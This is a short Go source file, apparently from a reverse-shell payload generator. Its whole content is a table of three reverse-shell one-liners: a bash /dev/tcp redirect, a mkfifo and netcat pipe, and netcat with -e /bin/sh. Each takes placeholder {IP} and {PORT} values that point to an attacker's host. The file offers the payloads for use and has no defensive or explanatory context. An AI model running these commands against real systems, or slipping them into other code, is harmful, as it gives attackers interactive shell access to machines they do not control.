package gen

var shells = [][2]string{
	{"bash", "bash -i >& /dev/tcp/{IP}/{PORT} 0>&1"},
	{"fifo", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {IP} {PORT} >/tmp/f"},
	{"nc", "nc {IP} {PORT} -e /bin/sh"},
}
